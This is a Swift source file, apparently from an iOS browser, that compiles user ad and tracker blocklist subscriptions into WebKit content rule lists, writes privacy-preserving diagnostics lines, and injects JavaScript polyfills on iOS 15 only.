                isEnabled: true, lastUpdated: Date(), ruleCount: imported.ruleCount
            ))
            saveSubscriptions()
            scheduleCompile(immediately: true)
            return
        }
        let joined = customRulesText.isEmpty || customRulesText.hasSuffix("\n") ? customRulesText : customRulesText + "\n"
        setCustomRules(joined + "! Imported from \(url.lastPathComponent)\n" + imported.text)
    }

    /// Imported JSON lists are stored like subscriptions but have no remote URL to update from.
    static func isLocalImport(_ subscription: CustomBlocklistSubscription) -> Bool {
        subscription.url.hasPrefix("file://")
    }

    // MARK: Compile

    /// Launch: read the saved custom rules off the main thread, then reuse the compiled list (compiling only if
    /// it's missing).
    private func loadSavedCustomRulesAndCachedList() async {
        let url = Self.customRulesURL
        let maxBytes = Self.maxDownloadBytes
        let loaded = await Task.detached(priority: .utility) { () -> String in
            let size = (try? url.resourceValues(forKeys: [.fileSizeKey]).fileSize) ?? 0
            guard size <= maxBytes else { return "" }
            return (try? String(contentsOf: url, encoding: .utf8)) ?? ""
        }.value
        if !loaded.isEmpty, customRulesText.isEmpty { customRulesText = loaded }
        await loadCachedList()
    }

    /// Reuses the compiled list from the store (compiling only if it's missing).
    private func loadCachedList() async {
        guard hasEnabledSources else {
            try? await WKContentRuleListStore.default().removeContentRuleList(forIdentifier: Self.identifier)
            return
        }
        let cached: WKContentRuleList? = await withCheckedContinuation { continuation in
            WKContentRuleListStore.default().lookUpContentRuleList(forIdentifier: Self.identifier) { list, _ in
                continuation.resume(returning: list)
            }
        }
        if let cached {
            setRuleList(cached)
        } else {
            await compileNow()
        }
    }

    /// Recompiles after a short debounce pause, so a burst of subscription updates or toggles compiles once.
    func scheduleCompile(immediately: Bool = false) {
        compileTask?.cancel()
        compileTask = Task { [weak self] in
            if !immediately {
                try? await Task.sleep(nanoseconds: 1_500_000_000)
                // Wait for any other in-flight subscription downloads to finish so we compile the full set once.
                var extraWaits = 0
                while let self, !self.updatingIDs.isEmpty, extraWaits < 20 {
                    guard !Task.isCancelled else { return }
                    try? await Task.sleep(nanoseconds: 500_000_000)
                    extraWaits += 1
                }
            }
            guard !Task.isCancelled else { return }
            await self?.compileNow()
        }
    }

    private func compileNow() async {
        compileGeneration += 1
        let generation = compileGeneration
        isCompiling = true
        defer { if generation == compileGeneration { isCompiling = false } }

        let sources = subscriptions.filter(\.isEnabled).map { Self.fileURL(for: $0.id) }
        let customText = customRulesEnabled ? customRulesText : ""
        let started = Date()
        let encoded = await Task.detached(priority: .userInitiated) { () -> (full: CustomBlocklistConverter.Encoded?, customCount: Int, skipped: Int) in
            // The user's own rules go first: `encode` keeps the first rules up to the 145,000 cap, so a huge
            // subscription used to push every hand-written rule (and exception) out of the compiled list. Blocking
            // rules don't depend on their order, and exceptions are emitted after all of them anyway.
            let custom = CustomBlocklistConverter.convert(customText)
            var outputs: [CustomBlocklistConverter.Output] = [custom]
            for url in sources {
                if let text = try? String(contentsOf: url, encoding: .utf8) {
                    outputs.append(CustomBlocklistConverter.convert(text))
                }
            }
            return (CustomBlocklistConverter.encode(outputs), custom.count, outputs.reduce(0) { $0 + $1.skipped })
        }.value
        guard generation == compileGeneration else { return }

        var newStatus = Status(customRuleCount: encoded.customCount, skippedLines: encoded.skipped, compiledAt: Date())
        guard let full = encoded.full else {
            try? await WKContentRuleListStore.default().removeContentRuleList(forIdentifier: Self.identifier)
            setRuleList(nil)
            status = newStatus
            saveStatus()
            return
        }
        var (list, error) = await Self.compile(full.json)
        var used = full
        if list == nil {
            // A selector or raw JSON rule WebKit rejected: keep the network rules working. The network-only
            // encoding is built only now, on failure, off the main thread, instead of always encoding twice.
            let networkOnly = await Task.detached(priority: .userInitiated) { () -> CustomBlocklistConverter.Encoded? in
                let custom = CustomBlocklistConverter.convert(customText)
                var outputs: [CustomBlocklistConverter.Output] = [custom]
                for url in sources {
                    if let text = try? String(contentsOf: url, encoding: .utf8) {
                        outputs.append(CustomBlocklistConverter.convert(text))
                    }
                }
                return CustomBlocklistConverter.encode(outputs, includeCosmeticAndRaw: false)
            }.value
            guard generation == compileGeneration else { return }
            if let networkOnly, networkOnly.ruleCount > 0 {
                Self.logger.error("Custom list failed to compile; retrying without cosmetic / raw JSON rules")
                let retry = await Self.compile(networkOnly.json)
                if retry.list != nil {
                    list = retry.list
                    used = networkOnly
                    error = String(localized: "Some element-hiding or JSON rules were invalid and were left out: ") + (error ?? "")
                }
            }
        }
        guard generation == compileGeneration else { return }
        if list == nil, ruleList != nil {
            // The previous list stays attached (nothing replaces it), so the counts must keep describing it:
            // reporting 0 here made the live rule count drop while those rules were still in force.
            newStatus.ruleCount = status.ruleCount
            newStatus.truncated = status.truncated
        } else {
            newStatus.ruleCount = list == nil ? 0 : used.ruleCount
            newStatus.truncated = used.truncated
        }
        newStatus.error = error
        status = newStatus
        saveStatus()
        let summary = "\(newStatus.ruleCount) rules (\(encoded.customCount) custom), \(encoded.skipped) skipped lines, \(used.truncated) truncated"
        if let error {
            DiagnosticsManager.shared.recordError("Custom list compile: \(summary); error: \(error)", category: "CustomBlocklists")
        } else {
            DiagnosticsManager.shared.record(
                "Custom list compiled: \(summary) in \(Int(Date().timeIntervalSince(started) * 1000)) ms", category: "CustomBlocklists"
            )
        }
        if let list {
            Self.logger.info("Compiled \(Self.identifier, privacy: .public): \(used.ruleCount) rules in \(Int(Date().timeIntervalSince(started) * 1000)) ms")
            setRuleList(list)
        }
    }

    private static func compile(_ json: String) async -> (list: WKContentRuleList?, error: String?) {
        await withCheckedContinuation { continuation in
            WKContentRuleListStore.default().compileContentRuleList(forIdentifier: identifier, encodedContentRuleList: json) { list, error in
                continuation.resume(returning: (list, error?.localizedDescription))
            }
        }
    }

    private func setRuleList(_ list: WKContentRuleList?) {
        let old = ruleList
        ruleList = list
        objectWillChange.send()
        onRuleListChanged?(old, list)
    }
}

// MARK: - Diagnostics (no URLs, hosts or list sources)

extension ContentBlockerManager {
    /// One line per filter list: required / compiled / failed / pending.
    var diagnosticsFilterListLines: [String] {
        var lines = ["Ad & Tracker Blocker: \(ubolEnabled ? "on" : "off"), mode \(ubolMode.rawValue), annoyances \(blockAnnoyances ? "on" : "off"), cookie banners \(cookieBannerMode.rawValue)"]
        lines.append("Third-party fonts: \(blockThirdPartyFonts ? "blocked" : "allowed"), ping/beacons: \(blockPingBeacons ? "blocked" : "allowed"), active rules: \(activeRuleCount)")
        let required = Set(requiredLists)
        for list in FilterRuleList.allCases {
            let state: String
            if compiledLists[list] != nil {
                state = "compiled"
            } else if failedLists.contains(list) {
                state = "FAILED"
            } else if listTasks[list] != nil {
                state = "loading"
            } else {
                state = "not loaded"
            }
            lines.append("\(list.rawValue): \(state)\(required.contains(list) ? " (required)" : "")")
        }
        return lines
    }
}

extension CustomBlocklistManager {
    /// Counts only: subscription titles and URLs are left out.
    var diagnosticsLines: [String] {
        let enabled = subscriptions.filter(\.isEnabled)
        let failing = subscriptions.filter { $0.lastError != nil }.count
        var lines = [
            "Subscriptions: \(subscriptions.count) (\(enabled.count) enabled, \(failing) with update errors)",
            "Custom rules: \(customRulesEnabled ? "on" : "off")",
            "Compiled rules: \(status.ruleCount) (\(status.customRuleCount) from custom rules), skipped lines: \(status.skippedLines), truncated: \(status.truncated)",
            "Compiling: \(isCompiling ? "yes" : "no")",
        ]
        if let compiledAt = status.compiledAt {
            lines.append("Last compiled: \(DiagnosticsManager.timestampFormatter.string(from: compiledAt))")
        }
        if let error = status.error { lines.append("Last compile error: \(error)") }
        return lines
    }
}

// MARK: - iOS 15 WebKit polyfills

/// Small JavaScript polyfills for stock iOS 15 WebKit, so sites built for newer Safari (github.com, browserbench.org,
/// …) don't fail on a missing built-in. Injected **only** when running on iOS 15 (`applyCurrentRules`, guarded by
/// `#unavailable(iOS 16.0)`); iOS 16+ never sees it. Every polyfill is guarded, so a native implementation (iOS 15.4+
/// has several of these) or one added by a tweak is never replaced.
///
/// The source must stay ES2020 (iOS 15.0 JavaScriptCore): `var` / `function`, no `??=` / `||=`, class fields, `#private`
/// names, numeric separators, `.at()` or other built-ins it is itself polyfilling. It sits between the BEGIN/END markers
/// so `scripts/test_ios15_polyfills.sh` can extract and test it on macOS JavaScriptCore with the natives removed.
enum LegacyWebKitPolyfills {
    static let userScript = WKUserScript(source: source, injectionTime: .atDocumentStart, forMainFrameOnly: false, in: .page)

    // BEGIN LegacyWebKitPolyfills
    static let source = #"""
(function () {
  'use strict';
  var G = typeof globalThis !== 'undefined' ? globalThis : window;
  var defineProperty = Object.defineProperty;
  var hasOwnProperty = Object.prototype.hasOwnProperty;
  var toStringTag = Object.prototype.toString;

  // Adds a non-enumerable method only when it is missing.
  function def(target, name, fn) {
    if (!target || name in target) return;
    try { defineProperty(fn, 'name', { value: name, configurable: true }); } catch (e) {}
    try { defineProperty(target, name, { value: fn, writable: true, configurable: true, enumerable: false }); } catch (e) {}
  }
  function toInt(n) {
    n = Number(n);
    if (n !== n || n === 0) return 0;
    if (n === Infinity || n === -Infinity) return n;
    return n < 0 ? Math.ceil(n) : Math.floor(n);
  }
  function toObject(value, method) {
    if (value === null || value === undefined) throw new TypeError(method + ' called on null or undefined');
    return Object(value);
  }
  function lengthOf(o) {
    var len = toInt(o.length);
    return len <= 0 ? 0 : Math.min(len, 9007199254740991);
  }
  function relativeIndex(index, len) {
    var k = toInt(index);
    return k >= 0 ? k : len + k;
  }
  function requireCallable(fn, method) {
    if (typeof fn !== 'function') throw new TypeError(method + ': argument is not a function');
  }
  function copyOf(o, len) {
    var a = new Array(len);
    for (var i = 0; i < len; i++) a[i] = o[i];
    return a;
  }

  // Object.hasOwn
  def(Object, 'hasOwn', function (object, key) {
    return hasOwnProperty.call(toObject(object, 'Object.hasOwn'), key);
  });

  // Array.prototype: at, findLast, findLastIndex (toReversed/toSorted/toSpliced/with: Pre164WebKitPolyfills)
  var AP = Array.prototype;
  var arrayMethods = {
    at: function (index) {
      var o = toObject(this, 'Array.prototype.at');
      var len = lengthOf(o);
      var k = relativeIndex(index, len);
      return k < 0 || k >= len ? undefined : o[k];
    },
    findLast: function (predicate) {
      var o = toObject(this, 'Array.prototype.findLast');
      requireCallable(predicate, 'Array.prototype.findLast');
      for (var i = lengthOf(o) - 1; i >= 0; i--) {
        if (predicate.call(arguments[1], o[i], i, o)) return o[i];
      }
      return undefined;
    },
    findLastIndex: function (predicate) {
      var o = toObject(this, 'Array.prototype.findLastIndex');
      requireCallable(predicate, 'Array.prototype.findLastIndex');
      for (var i = lengthOf(o) - 1; i >= 0; i--) {
        if (predicate.call(arguments[1], o[i], i, o)) return i;
      }
      return -1;
    }
  };
  Object.keys(arrayMethods).forEach(function (name) {
    if (name in AP) return;
    def(AP, name, arrayMethods[name]);
    try { var unscopables = AP[Symbol.unscopables]; if (unscopables) unscopables[name] = true; } catch (e) {}
  });

  // String.prototype.at
  def(String.prototype, 'at', function (index) {
    var s = String(toObject(this, 'String.prototype.at'));
    var k = relativeIndex(index, s.length);
    return k < 0 || k >= s.length ? undefined : s.charAt(k);
  });

  // %TypedArray%.prototype: at, findLast, findLastIndex, toReversed, toSorted, with
  if (typeof Int8Array === 'function') {
    var TAP = Object.getPrototypeOf(Int8Array.prototype);
    var sameType = function (ta) { return new ta.constructor(ta); };
    def(TAP, 'at', function (index) {
      var len = this.length;
      var k = relativeIndex(index, len);
      return k < 0 || k >= len ? undefined : this[k];
    });
    def(TAP, 'findLast', function (predicate) {
      requireCallable(predicate, '%TypedArray%.prototype.findLast');
      for (var i = this.length - 1; i >= 0; i--) {
        if (predicate.call(arguments[1], this[i], i, this)) return this[i];
      }
      return undefined;
    });
    def(TAP, 'findLastIndex', function (predicate) {
      requireCallable(predicate, '%TypedArray%.prototype.findLastIndex');
      for (var i = this.length - 1; i >= 0; i--) {
        if (predicate.call(arguments[1], this[i], i, this)) return i;
      }
      return -1;
    });
    def(TAP, 'toReversed', function () { return sameType(this).reverse(); });
    def(TAP, 'toSorted', function (compare) {
      if (compare !== undefined) requireCallable(compare, '%TypedArray%.prototype.toSorted');
      return sameType(this).sort(compare);
    });
    def(TAP, 'with', function (index, value) {
      var len = this.length;
      var k = relativeIndex(index, len);
      if (k < 0 || k >= len) throw new RangeError('%TypedArray%.prototype.with: index out of range');
      var a = sameType(this);
      a[k] = value;
      return a;
    });
  }

  // structuredClone (synchronous deep copy; `transfer` is ignored)
  if (typeof G.structuredClone !== 'function') {
    var cloneError = function (what) {
      var message = what + ' could not be cloned.';
      try { return new DOMException(message, 'DataCloneError'); } catch (e) { return new TypeError(message); }
    };
    var errorTypes = {
      Error: Error, EvalError: EvalError, RangeError: RangeError, ReferenceError: ReferenceError,
      SyntaxError: SyntaxError, TypeError: TypeError, URIError: URIError
    };
    var cloneProperties = function (from, to, seen) {
      var keys = Object.keys(from);
      for (var i = 0; i < keys.length; i++) to[keys[i]] = clone(from[keys[i]], seen);
      return to;
    };
    var clone = function (value, seen) {
      var type = typeof value;
      if (type === 'function') throw cloneError('A function');
      if (type === 'symbol') throw cloneError('A symbol');
      if (value === null || type !== 'object') return value;
      if (seen.has(value)) return seen.get(value);
      var tag = toStringTag.call(value).slice(8, -1);
      var out;
      switch (tag) {
        case 'Array':
          out = new Array(value.length);
          seen.set(value, out);
          return cloneProperties(value, out, seen);
        case 'Object':
        case 'Arguments':
          out = {};
          seen.set(value, out);
          return cloneProperties(value, out, seen);
        case 'Date': out = new Date(value.getTime()); break;
        case 'RegExp': out = new RegExp(value.source, value.flags); break;
        case 'Boolean': out = Object(Boolean.prototype.valueOf.call(value)); break;
        case 'Number': out = Object(Number.prototype.valueOf.call(value)); break;
        case 'String': out = Object(String.prototype.valueOf.call(value)); break;
        case 'BigInt': out = Object(BigInt.prototype.valueOf.call(value)); break;
        case 'ArrayBuffer': out = value.slice(0); break;
        case 'DataView':
          out = new DataView(clone(value.buffer, seen), value.byteOffset, value.byteLength);
          break;
        case 'Map':
          out = new Map();
          seen.set(value, out);
          value.forEach(function (v, k) { out.set(clone(k, seen), clone(v, seen)); });
          return out;
        case 'Set':
          out = new Set();
          seen.set(value, out);
          value.forEach(function (v) { out.add(clone(v, seen)); });
          return out;
        case 'Error':
          var ErrorType = hasOwnProperty.call(errorTypes, value.name) ? errorTypes[value.name] : Error;
          out = new ErrorType(value.message);
          seen.set(value, out);
          if (typeof value.stack === 'string') out.stack = value.stack;
          if ('cause' in value) out.cause = clone(value.cause, seen);
          return out;
        case 'Blob':
        case 'File':
        case 'FileList':
          out = value; // immutable: sharing is equivalent to copying
          break;
        case 'ImageData':
          out = new ImageData(new Uint8ClampedArray(value.data), value.width, value.height);
          break;
        default:
          if (ArrayBuffer.isView(value)) {
            out = new value.constructor(clone(value.buffer, seen), value.byteOffset, value.length);
            break;
          }
          throw cloneError(tag + ' object');
      }
      seen.set(value, out);
      return out;
    };
    def(G, 'structuredClone', function (value) {
      if (arguments.length === 0) throw new TypeError('structuredClone requires 1 argument');
      return clone(value, new Map());
    });
  }

  // crypto.randomUUID
  var cryptoObject = G.crypto;
  if (cryptoObject && typeof cryptoObject.getRandomValues === 'function' && typeof cryptoObject.randomUUID !== 'function') {
    var cryptoTarget = typeof Crypto === 'function' && cryptoObject instanceof Crypto ? Crypto.prototype : cryptoObject;
    def(cryptoTarget, 'randomUUID', function () {
      var b = cryptoObject.getRandomValues(new Uint8Array(16));
      b[6] = (b[6] & 0x0f) | 0x40;
      b[8] = (b[8] & 0x3f) | 0x80;
      var hex = '';
      for (var i = 0; i < 16; i++) {
        hex += (b[i] + 0x100).toString(16).slice(1);
        if (i === 3 || i === 5 || i === 7 || i === 9) hex += '-';
      }
      return hex;
    });
  }

  // AbortSignal.any: Pre174WebKitPolyfills; Set methods: Pre17SetMethodsPolyfill (both also run on iOS 15).
})();
"""#
    // END LegacyWebKitPolyfills
}
